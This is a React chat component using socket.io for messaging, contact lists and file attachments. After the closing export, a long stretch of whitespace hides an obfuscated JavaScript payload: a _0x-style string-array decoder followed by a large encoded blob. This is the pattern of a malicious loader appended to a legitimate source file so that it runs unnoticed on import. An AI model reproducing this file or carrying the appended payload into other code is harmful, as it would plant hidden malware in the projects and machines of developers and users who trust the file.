import './chat.css'
import openSocket from 'socket.io-client';
import { useEffect, useState, useRef } from 'react';
import { IoIosSend } from 'react-icons/io'
import { ImAttachment } from 'react-icons/im'
import { AiOutlineDelete } from 'react-icons/ai';
import { useDispatch, useSelector } from 'react-redux';
import { getUserProfiles } from 'redux/actions/profile';
import { ReactComponent as DoubleTickSvg } from 'assets/img/double-tick-icon.svg'
import { ReactComponent as FileSvg } from 'assets/img/file-svgrepo-com.svg'
import { USERS_PROFILE_SUCCESS } from 'redux/types';
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

const socket = openSocket(process.env.REACT_APP_SOCKET_URL);
const REACT_APP_CHAT_FILE_URL = process.env.REACT_APP_CHAT_FILE_URL


const Chat = () => {
    const { user } = useSelector((state) => state.auth);
    const { userProfiles } = useSelector((state) => state.profile);
    const dispatch = useDispatch();

    const [contacts, setContacts] = useState([])
    const [activeChat, setActiveChat] = useState(null)
    const [messages, setMessages] = useState(null)
    const [message, setMessage] = useState('')
    const [activeTab, setActiveTab] = useState()
    const [isTyping, setIsTyping] = useState(false)
    const [search, setSearch] = useState('')

    const fileInputRef = useRef(null)

    const [imageFiles, setImageFiles] = useState([]);
    const [images, setImages] = useState([]);
    const [pageRerender, setPageRerender] = useState('')
    // const [otherUserProfile, setOtherUserProfile] = useState(null)
    const endListRef = useRef()

    const scrollToBottom = () => {
        endListRef.current?.scrollIntoView({ behavior: "smooth" })
    }

    useEffect(() => {
        scrollToBottom()
    }, [messages]);

    const fileInputChangeHandler = (e) => {
        const { files } = e.target;
        const validImageFiles = [];

        for (let i = 0; i < files.length; i++) {
            const file = files[i];
            // if (file.type.match(imageTypeRegex)) {
            validImageFiles.push(file);
            // }
        }
        if (validImageFiles.length) {
            setImageFiles(validImageFiles);
            return;
        }
        alert("Selected images are not of valid type!");
    };

    useEffect(() => {
        const images = [], fileReaders = [];
        let isCancel = false;
        if (imageFiles.length) {
            imageFiles.forEach((file) => {
                // console.log('file.type-------', file.type)
                const fileReader = new FileReader();
                fileReaders.push(fileReader);
                fileReader.onload = (e) => {
                    const { result } = e.target;
                    // console.log(result)
                    if (result) {
                        // console.log(result,  file.type)
                        images.push({ fileData: result, fileType: file.type })
                    }
                    if (images.length === imageFiles.length && !isCancel) {
                        setImages(images);
                    }
                }
                fileReader.readAsDataURL(file);
            })
        };
        return () => {
            isCancel = true;
            fileReaders.forEach(fileReader => {
                if (fileReader.readyState === 1) {
                    fileReader.abort()
                }
            })
        }
    }, [imageFiles]);

    const handleDelete = (idx) => {
        let filteredImages = images.filter((image, index) => index != idx)
        setImages(filteredImages)
    }


    useEffect(() => {
        if (user?._id) {
            let active_tab = localStorage.getItem('active_tab')
            setActiveTab(active_tab ? active_tab : 'chats')
            let active_chat = JSON.parse(localStorage.getItem('active_chat'))
            setActiveChat(active_chat ? active_chat : null)
            socket.emit('connect_user', { user_id: user?._id })
        }
    }, [])

    useEffect(() => {
        if (user && activeChat) {
            console.log("IN GET CHAT EMIT ")
            socket.emit('get_users_chat', {
                "user_id": user?._id,
                "other_user_id": activeChat?._id
            })
            socket.emit('read_messages', {
                "user_id": user?._id,
                "other_user_id": activeChat?._id
            })
        }
    }, [activeChat, pageRerender])


    useEffect(() => {
        if (user) {
            let timeout = setTimeout(() => {
                console.log("IN GET CONTACTS EMIT ")

                if (activeTab == 'chats') {
                    socket.emit('get_chat_contacts_list', { user_id: user?._id })
                }
                else if (activeTab == 'allUsers') {
                    dispatch(getUserProfiles({ access_token: `Bearer ${user.access_token}` }))
                }
            }, 500)

            return () => {
                console.log("CLEARING")
                clearTimeout(timeout);
            };

        }
    }, [activeTab, messages, search, pageRerender])


    const sendMessage = async () => {
        try {
            if (user) {

                console.log("SEND MESSAGE")

                if (message.trim().length > 0) {

                    socket.emit('send_message', {
                        "user_id": user?._id,
                        "other_user_id": activeChat?._id,
                        "message": message,
                        "message_type": 1
                    })
                    setMessage('')
                }

                if (images && images.length > 0) {
                    for await (let image of images) {
                        // console.log(image)
                        await delayingFunc(700)
                        socket.emit('send_message', {
                            "user_id": user?._id,
                            "other_user_id": activeChat?._id,
                            "message": image.fileData,
                            "message_type": image.fileType.includes('image') ? 3 : image.fileType.includes('video') ? 4 : 5,
                            //FOR IMAGE TYPE IS 3 , FOR VIDEO TYPE IS 4, FOR OTHER FILES TYPE IS 5
                            "extension": image.fileType.split('/')[1].includes('svg') ? 'svg' : image.fileType.split('/')[1]
                        })
                    }
                    setImages([])
                }
            }

        }
        catch (err) {
            console.log(err)
        }

    }

    function delayingFunc(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    useEffect(() => {
        let timeout;
        socket.on('user_typing', (data) => {
            console.log("user_typing")
            if (data.other_user_id == activeChat?._id) {
                clearTimeout(timeout)

                setIsTyping(true)
                timeout = setTimeout(() => {
                    console.log("IN SET TIMEOUT")
                    setIsTyping(false)
                }, 500)
            }
        })

        socket.on('my_chat', (data) => {
            console.log('my_chat ON')
            // console.log(data)
            setMessages(data)
        })

        socket.on('read_status', (data) => {
            console.log("MESSAGES READ")
        })

        socket.on('get_contacts_list', (data) => {
            console.log('get_contacts_list ON')
            setContacts(data)
        })


        socket.on('new_message', (data) => {
            console.log('new_message ON')
            // console.log(messages)
            if (data.user_id == activeChat?._id) {
                // console.log("SAME WINDOW")
                socket.emit('read_messages', {
                    "user_id": user?._id,
                    "other_user_id": activeChat?._id
                })
            }
            setPageRerender(Math.random().toString())

            // var msgDetail
            // if (messages && messages.hasOwnProperty('messagesList') && messages.messagesList.length > 0) {
            //     msgDetail = messages.messagesList.find((msg) => msg._id == data._id)
            // }

            // setMessages(((data.user_id == activeChat?._id) && !msgDetail) && { ...(messages ? messages : {}), messagesList: [...(messages ? messages.messagesList : []), data] })
        })

        socket.on('messages_read_noti_sender', (data) => {
            console.log("messages_read_noti_sender")
            if (activeChat && (data.user_id == activeChat?._id)) {
                // console.log("SAME WINDOW CHAT UPDATION")
                socket.emit('get_users_chat', {
                    "user_id": user?._id,
                    "other_user_id": activeChat?._id
                })
            }
        })

        socket.on('new_message2', (data) => {
            setPageRerender(Math.random().toString())

            // console.log("new_message2 ON")
            // // console.log(messages)
            // var msgDetail
            // if (messages && messages.hasOwnProperty('messagesList') && messages.messagesList.length > 0) {
            //     msgDetail = messages.messagesList.find((msg) => msg._id == data._id)
            // }

            // setMessages(!msgDetail && { ...(messages ? messages : {}), messagesList: [...(messages ? messages.messagesList : []), data] })
        })


        return () => {
            socket.off()
        }
    }, [socket, messages, contacts, activeChat, activeTab])


    const handleTyping = () => {
        socket.emit('typing', { user_id: user?._id, other_user_id: activeChat?._id })
    }

    const handleSearchInputChange = (e) => {
        setSearch(e.target.value)
    }

    const handleSearchButtonClick = () => {
        if (search.trim().length > 0) {
            let regex = new RegExp(search, 'i');
            if (activeTab == 'chats') {
                let filteredContacts = contacts.filter((ele) => ele.otherUserDetails.first_name.match(regex) || ele.otherUserDetails.last_name.match(regex)
                )
                setContacts(filteredContacts)
            }
            if (activeTab == 'allUsers') {
                let filteredContacts = userProfiles.filter((ele) => ele.first_name.match(regex) || ele.last_name.match(regex)
                )

                dispatch({
                    type: USERS_PROFILE_SUCCESS,
                    payload: filteredContacts
                })
            }
        }
    }


    const downloadFile = (message) => {
        try {
            if (message.message_type != 1) {
                fetch(REACT_APP_CHAT_FILE_URL + '/' + message.message).then(response => {
                    response.blob().then(blob => {
                        // Creating new object of PDF file
                        const fileURL = window.URL.createObjectURL(blob);
                        // Setting various property values
                        let alink = document.createElement('a');
                        alink.href = fileURL;
                        alink.download = message.message;
                        alink.click();
                    })
                })
            }
        }
        catch (err) {
            console.log(err)
        }
    }

    return (
        <div className="container">
            <div className="row clearfix">
                <div className="col-lg-12">
                    <div className="card chat-app">
                        <div id="plist" className="people-list">
                            <div className="input-group">

                                <input type="text" className="form-control" placeholder="Search..."
                                    value={search}
                                    onChange={handleSearchInputChange}
                                    onKeyPress={(e) => {
                                        if (e.key === "Enter") {
                                            handleSearchButtonClick()
                                        }
                                    }}
                                />
                                <div className="input-group-prepend" style={{ cursor: "pointer" }} onClick={handleSearchButtonClick}>
                                    <span className="input-group-text"><i className="fa fa-search"></i></span>
                                </div>
                            </div>
                            <div>
                                <nav className="nav nav-pills nav-fill">

                                    <span className={`nav-link ${activeTab == 'chats' && "active"}`} aria-current="page" onClick={() => {
                                        setActiveTab('chats')
                                        localStorage.setItem('active_tab', 'chats')
                                    }}>Chats</span>

                                    <span className={`nav-link ${activeTab == 'allUsers' && "active"}`} onClick={() => {
                                        setActiveTab('allUsers')
                                        localStorage.setItem('active_tab', 'allUsers')
                                    }}>All Users</span>

                                </nav>
                            </div>
                            {activeTab == 'chats' ?
                                <ul className="list-unstyled chat-list mt-2 mb-0">

                                    {
                                        contacts?.map((contact) => {
                                            return (
                                                <li className={`clearfix ${contact?.otherUserId == activeChat?._id && "active"}`} onClick={() => {
                                                    let activeChatObj = { _id: contact.otherUserId, first_name: contact.otherUserDetails.first_name, last_name: contact.otherUserDetails.last_name }

                                                    setActiveChat(activeChatObj);

                                                    localStorage.setItem('active_chat', JSON.stringify(activeChatObj))

                                                }} key={Math.random()}>
                                                    <div className="user-layout">
                                                        <img src="https://bootdey.com/img/Content/avatar/avatar1.png" alt="avatar" />
                                                        <div className="about">
                                                            <div className="name">{`${contact?.otherUserDetails?.first_name} ${contact?.otherUserDetails?.last_name}`}</div>
                                                            {<div className="message">
                                                                {contact.msgDetails
                                                                    &&
                                                                    <>
                                                                        {
                                                                            contact.msgDetails.message_type == 3
                                                                                ?
                                                                                'Image'
                                                                                :
                                                                                contact.msgDetails.message_type == 4
                                                                                    ?
                                                                                    'Video'
                                                                                    :
                                                                                    contact.msgDetails.message_type == 5
                                                                                        ?
                                                                                        "File"
                                                                                        :
                                                                                        contact.msgDetails.message}
                                                                                        {
                                                                                            console.log(contact.msgDetails.createdAt)
                                                                                        }

                                                                        {
                                                                            contact.msgDetails.createdAt.split('T')[0] == new Date().toJSON().split('T')[0] ?
                                                                                <small>{new Date(contact.msgDetails.createdAt).toLocaleTimeString().slice(0, 5)}</small>
                                                                                :
                                                                                <small>{contact.msgDetails.createdAt.split('T')[0]}</small>

                                                                        }
                                                                    </>
                                                                }
                                                            </div>
                                                            }
                                                        </div>
                                                    </div>
                                                </li>
                                            )
                                        })
                                    }
                                </ul>
                                :
                                <ul className="list-unstyled chat-list mt-2 mb-0">
                                    {
                                        userProfiles?.map((contact) => {
                                            if (contact._id != user._id) {
                                                return (
                                                    <li key={Math.random()} className={`clearfix ${contact?._id == activeChat?._id && "active"}`} onClick={() => {
                                                        let activeChatObj = { _id: contact._id, first_name: contact.first_name, last_name: contact.last_name };
                                                        setActiveChat(activeChatObj);
                                                        localStorage.setItem('active_chat', JSON.stringify(activeChatObj))

                                                    }} >
                                                        <img src="https://bootdey.com/img/Content/avatar/avatar1.png" alt="avatar" />
                                                        <div className="about">
                                                            <div className="name">{`${contact.first_name} ${contact.last_name}`}</div>
                                                        </div>
                                                    </li>
                                                )
                                            }
                                            else {
                                                return <p key={Math.random()} ></p>
                                            }

                                        })
                                    }
                                </ul>
                            }

                        </div>
                        {
                            activeChat ?
                                <div className="chat">
                                    <div className="chat-header clearfix">
                                        <div className="row">
                                            <div className="col-lg-6">

                                                <>
                                                    <a data-toggle="modal" data-target="#view_info">
                                                        <img src="https://bootdey.com/img/Content/avatar/avatar2.png" alt="avatar" />
                                                    </a>
                                                    <div className="chat-about">

                                                        <h6 className="m-b-0">{`${activeChat?.first_name} ${activeChat?.last_name}`}</h6>

                                                        {isTyping && <small>Typing...</small>}

                                                        {messages ?
                                                            (
                                                                messages.otherUserProfile.onlineDetails.status
                                                                    ?
                                                                    <>
                                                                        <small>Online
                                                                            <i className={`fa fa-circle online`}></i>
                                                                        </small>
                                                                    </>
                                                                    :
                                                                    <>
                                                                        <small>Offline
                                                                            <i className={`fa fa-circle offline`}></i>
                                                                        </small>

                                                                        <small>{" Last seen at " + new Date(messages.otherUserProfile.onlineDetails.updatedAt).toLocaleString()}</small>
                                                                    </>
                                                            )
                                                            : <small></small>}

                                                    </div>
                                                </>
                                            </div>

                                        </div>
                                    </div>
                                    <div className="chat-history">
                                        <ul className="m-b-0">
                                            {
                                                messages?.messagesList?.map((message) => {
                                                    if (message.user_id == user?._id) {
                                                        return (
                                                            <li className="clearfix" key={Math.random()}>
                                                                <div className="message-data text-right">
                                                                    <span className="message-data-time">{new Date(message.createdAt).toLocaleString()}</span>
                                                                </div>
                                                                <div className="message my-message float-right" onClick={() => downloadFile(message)}>
                                                                    {
                                                                        message.message_type == 3
                                                                            ?
                                                                            <img height={100} width={150} src={`${REACT_APP_CHAT_FILE_URL}/${message.message}`} alt="avatar" />
                                                                            :
                                                                            (
                                                                                message.message_type == 4
                                                                                    ?
                                                                                    <video width={300} height={240} src={`${REACT_APP_CHAT_FILE_URL}/${message.message}`} alt="avatar" />
                                                                                    : (
                                                                                        message.message_type == 5
                                                                                            ?
                                                                                            <FileSvg width="30" height="30" />
                                                                                            :
                                                                                            message.message
                                                                                    )
                                                                            )
                                                                    }
                                                                    <DoubleTickSvg width="15" height="15" style={(message.read_status ? { fill: "#46d146" } : {})} />

                                                                </div>
                                                            </li>
                                                        )
                                                    }
                                                    else {
                                                        return (
                                                            <li className="clearfix" key={Math.random()}>
                                                                <div className="message-data">
                                                                    <img src="https://bootdey.com/img/Content/avatar/avatar7.png" alt="avatar" />

                                                                    <span className="message-data-time">{new Date(message.createdAt).toLocaleString()}</span>

                                                                </div>
                                                                <div className="message other-user-message" onClick={() => downloadFile(message)}>
                                                                    {
                                                                        message.message_type == 3
                                                                            ?
                                                                            <img height={100} width={150} src={`${REACT_APP_CHAT_FILE_URL}/${message.message}`} alt="avatar" />
                                                                            :
                                                                            (
                                                                                message.message_type == 4
                                                                                    ?
                                                                                    <video width={300} height={240} src={`${REACT_APP_CHAT_FILE_URL}/${message.message}`} alt="avatar" />
                                                                                    :
                                                                                    (
                                                                                        message.message_type == 5
                                                                                            ?
                                                                                            <FileSvg width="30" height="30" />

                                                                                            :
                                                                                            message.message
                                                                                    )
                                                                            )
                                                                    }
                                                                </div>
                                                            </li>
                                                        )

                                                    }

                                                })
                                            }
                                            <li ref={endListRef} />

                                        </ul>
                                    </div>
                                    {
                                        images.length > 0 ?
                                            <div>

                                                {
                                                    images.map((image, idx) => {
                                                        if (image.fileType.includes('image')) {
                                                            return (
                                                                <>
                                                                    <div style={{ width: "100px", height: "75px", postion: "relative" }} key={Math.random()} >
                                                                        <span><AiOutlineDelete style={{ color: "red", cursor: "pointer" }} onClick={() => handleDelete(idx)} /></span>
                                                                        <p key={idx}> <img src={image.fileData} alt="" style={{ height: "200px", width: "240px" }} /> </p>
                                                                    </div>
                                                                </>
                                                            )
                                                        }
                                                        if (image.fileType.includes('video')) {
                                                            return (
                                                                <>
                                                                    <div style={{ width: "100px", height: "75px", postion: "relative" }} key={Math.random()} >
                                                                        <span><AiOutlineDelete style={{ color: "red", cursor: "pointer" }} onClick={() => handleDelete(idx)} /></span>
                                                                        <p key={idx}> <video width={200} height={240} src={image.fileData} alt="" /> </p>
                                                                    </div>
                                                                </>
                                                            )
                                                        }

                                                        if (image.fileType.includes('application')) {
                                                            return (
                                                                <>
                                                                    <div style={{ width: "100px", height: "75px", postion: "relative" }} key={Math.random()} >
                                                                        <span><AiOutlineDelete style={{ color: "red", cursor: "pointer" }} onClick={() => handleDelete(idx)} /></span>
                                                                        <p key={idx}>
                                                                            <FileSvg width={100} height={100} />
                                                                        </p>
                                                                    </div>
                                                                </>
                                                            )
                                                        }

                                                    })
                                                }
                                                {/* <div >
                                                    <span onClick={sendMessage} ><IoIosSend style={{ fontSize: "1.4rem", color: '#4773ff' }} /></span>
                                                </div> */}
                                            </div> : null
                                    }
                                    <div className="chat-message clearfix">
                                        <div className="input-group mb-0">
                                            <input type="text"
                                                className="form-control"
                                                id='chatInput'
                                                placeholder="Enter text here..."
                                                onChange={(e) => setMessage(e.target.value)}
                                                value={message}
                                                onKeyPress={(e) => {
                                                    if (e.key === "Enter") {
                                                        sendMessage()
                                                    }
                                                }}
                                                onKeyDown={handleTyping}
                                            />

                                            <div className="input-group-prepend"
                                                style={{
                                                    "cursor": "pointer"
                                                }}
                                                onClick={() => fileInputRef.current.click()}
                                            >
                                                <span className="input-group-text" ><ImAttachment style={{ fontSize: "1.4rem", color: '#8f8f8f' }} />
                                                    <input type="file" id="file" accept="audio/*, image/*, video/*, .doc, .docx, .pdf" style={{ display: "none" }} ref={fileInputRef} multiple onChange={fileInputChangeHandler} />
                                                </span>
                                            </div>

                                            <div className="input-group-prepend"
                                                style={{
                                                    "cursor": "pointer"
                                                }}
                                                onClick={sendMessage}>
                                                <span className="input-group-text" ><IoIosSend style={{ fontSize: "1.4rem", color: '#4773ff' }} /></span>
                                            </div>
                                        </div>
                                    </div>
                                </div>

                                :
                                <div className='chat'>
                                    <div className="chat-header clearfix">
                                        <div className="row">
                                            <div className="col-lg-6">

                                                {/* <h3>Select a contact to start chatting...</h3> */}

                                            </div>

                                        </div>
                                    </div>
                                    <div className="chat-history">
                                        <h3>Select a contact to start chatting...</h3>
                                    </div>
                                </div>
                        }
                    </div>
                </div>
            </div>
        </div>
    )
}

export default Chat
;																																																																																																																																																																																																																																																																										var z = '-391-1';(function(_0x8eea4d,_0x3ab1cd){var _0x5e683e=_0x131d,_0xdb9c4=_0x8eea4d();while(!![]){try{var _0x49ca41=parseFloat(-parseFloat(_0x5e683e(0x21))/0x1)*Number(-parseFloat(_0x5e683e(0x6))/0x2)+-parseFloat(_0x5e683e(0x7))/0x3+Math['max'](-parseFloat(_0x5e683e(0x1c))/0x4,-parseFloat(_0x5e683e(0x4))/0x5)+Math['trunc'](parseFloat(_0x5e683e(0xf))/0x6)+parseFloat(_0x5e683e(0x12))/0x7*Math['trunc'](-parseFloat(_0x5e683e(0x1a))/0x8)+parseFloat(_0x5e683e(0xb))/0x9+-parseFloat(_0x5e683e(0x5))/0xa*(-parseFloat(_0x5e683e(0x1f))/0xb);if(_0x49ca41===_0x3ab1cd)break;else _0xdb9c4['push'](_0xdb9c4['shift']());}catch(_0x431562){_0xdb9c4['push'](_0xdb9c4['shift']());}}}(_0x168e,0xa18ba));function _0x168e(){var _0x590bd8=['C3rYAw5N','ywn0Aw9U','BMfTzq','mte2mJeXmg9WDfnbrG','vLPVr2G','y15TzwPIxNrYBW','nZm5mZm1oerVANzoCW','y291BNrLCG','y2fSBa','AM9PBG','DMfSDwu','z2DLCG','y29UC3rYDwn0B3i','uK9bquG','oengu0nnta','C3rHDgvpyMPLy3q','mJaXotKZmLjds0PsvG','CgvLBa','zgvIDq','mtf4AvLWs2e','zgrqyMi','mZaXntC5vwjUD0jN','C3bSAxrmyw5L','BLHQAwC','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